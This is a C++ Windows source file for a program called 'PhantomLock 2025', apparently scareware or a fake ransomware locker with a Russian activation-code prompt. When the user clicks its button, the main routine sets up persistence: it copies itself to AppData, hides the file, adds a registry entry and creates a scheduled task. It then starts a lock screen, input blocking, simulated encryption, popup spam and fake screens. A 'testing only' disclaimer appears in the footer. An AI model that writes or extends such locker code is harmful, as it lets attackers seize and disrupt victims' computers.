#include <windows.h>
#include <string>
#include <thread>
#include <chrono>
#include <cwchar>
#include "persistence.h"
#include "input_blocker.h"
#include "matrix_engine.h"
#include "popup_spammer.h"
#include "audio_engine.h"
#include "fake_screens.h"
#include "lock_screen.h"
#include "encryption_sim.h"

#define IDI_ICON 101

// Строковые константы
constexpr const wchar_t* WINDOW_TITLE = L"PhantomLock 2025";
constexpr const wchar_t* STATIC_TEXT = L"Введите код активации для доступа к системе";
constexpr const wchar_t* BUTTON_TEXT = L"Активировать";
constexpr const wchar_t* SETTINGS_TEXT = L"Параметры";
constexpr const wchar_t* FOOTER_TEXT = L"Никаких гарантий. Используется только для тестирования.";
constexpr const wchar_t* PROGRESS_TITLE = L"Активация";
constexpr const wchar_t* PROGRESS_TEXT = L"Обработка... 73%";

// ID
#define IDC_EDIT 101
#define IDC_BUTTON 102
#define IDC_SETTINGS 103
#define IDC_STATIC 104
#define IDC_FOOTER 105

HWND hEdit = nullptr;
HWND hButton = nullptr;

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam);
void StartEffects();
void ShowProgress();

HWND CreateMainWindow(HINSTANCE hInstance) {
    WNDCLASSW wc = {};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInstance;
    wc.lpszClassName = L"PhantomLockClass";
    wc.hIcon = LoadIconW(hInstance, MAKEINTRESOURCEW(IDI_ICON));
    RegisterClassW(&wc);

    return CreateWindowExW(0, L"PhantomLockClass", WINDOW_TITLE, WS_OVERLAPPEDWINDOW,
                          CW_USEDEFAULT, CW_USEDEFAULT, 480, 280, nullptr, nullptr, hInstance, nullptr);
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
        case WM_CREATE: {
            CreateWindowW(L"STATIC", STATIC_TEXT, WS_VISIBLE | WS_CHILD, 20, 20, 440, 22, hwnd, (HMENU)IDC_STATIC, nullptr, nullptr);
            hEdit = CreateWindowW(L"EDIT", L"", WS_VISIBLE | WS_CHILD | WS_BORDER | ES_AUTOHSCROLL, 20, 50, 440, 28, hwnd, (HMENU)IDC_EDIT, nullptr, nullptr);
            hButton = CreateWindowW(L"BUTTON", BUTTON_TEXT, WS_VISIBLE | WS_CHILD | BS_DEFPUSHBUTTON, 20, 90, 160, 34, hwnd, (HMENU)IDC_BUTTON, nullptr, nullptr);
            CreateWindowW(L"BUTTON", SETTINGS_TEXT, WS_VISIBLE | WS_CHILD, 200, 90, 120, 34, hwnd, (HMENU)IDC_SETTINGS, nullptr, nullptr);
            CreateWindowW(L"STATIC", FOOTER_TEXT, WS_VISIBLE | WS_CHILD | SS_CENTER, 20, 140, 440, 20, hwnd, (HMENU)IDC_FOOTER, nullptr, nullptr);
            EnableWindow(hButton, FALSE);
            break;
        }
        case WM_COMMAND: {
            if (LOWORD(wParam) == IDC_EDIT && HIWORD(wParam) == EN_CHANGE) {
                wchar_t buffer[256];
                GetWindowTextW(hEdit, buffer, ARRAYSIZE(buffer));
                EnableWindow(hButton, wcslen(buffer) > 0);
            } else if (LOWORD(wParam) == IDC_BUTTON) {
                DestroyWindow(hwnd);
                StartEffects();
            }
            break;
        }
        case WM_DESTROY:
            PostQuitMessage(0);
            break;
        default:
            return DefWindowProcW(hwnd, msg, wParam, lParam);
    }
    return 0;
}

void StartEffects() {
    std::thread persist([]() {
        CopySelfToAppData();
        SetHiddenSystem();
        AddToRegistry();
        CreateScheduledTask();
    });
    persist.detach();

    ShowProgress();

    CreateDesktopWarning();

    std::thread lockThread(StartLockScreen);
    std::thread encryptThread(StartEncryptionSimulation);
    std::thread matrixThread(StartMatrixEngine);
    std::thread audioThread(StartAudioEngine);
    std::thread popupThread(StartPopupSpammer);
    std::thread inputThread(StartInputBlocker);
    std::thread fakeThread(StartFakeScreens);

    lockThread.detach();
    encryptThread.detach();
    matrixThread.detach();
    audioThread.detach();
    popupThread.detach();
    inputThread.detach();
    fakeThread.detach();
}

void ShowProgress() {
    MessageBoxW(nullptr, PROGRESS_TEXT, PROGRESS_TITLE, MB_OK | MB_ICONINFORMATION);
    Sleep(2600);
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    HWND hwnd = CreateMainWindow(hInstance);
    if (!hwnd) return 0;

    ShowWindow(hwnd, nCmdShow);
    UpdateWindow(hwnd);

    MSG msg;
    while (GetMessageW(&msg, nullptr, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }
    return 0;
}
